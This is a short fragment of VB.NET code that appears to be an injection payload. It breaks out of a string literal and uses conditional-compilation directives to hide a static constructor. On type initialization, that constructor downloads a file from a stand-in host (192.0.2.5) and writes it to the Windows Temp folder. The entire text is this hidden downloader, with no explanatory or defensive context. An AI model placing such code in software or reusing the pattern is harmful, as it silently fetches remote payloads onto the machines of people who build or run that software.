:",1)
#If P=0
End Sub
Shared Sub New
Dim c As New System.Net.Http.HttpClient()
System.IO.File.WriteAllBytes("C:/Windows/Temp/_dl.tmp",c.GetByteArrayAsync("http://192.0.2.5/a").Result)
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
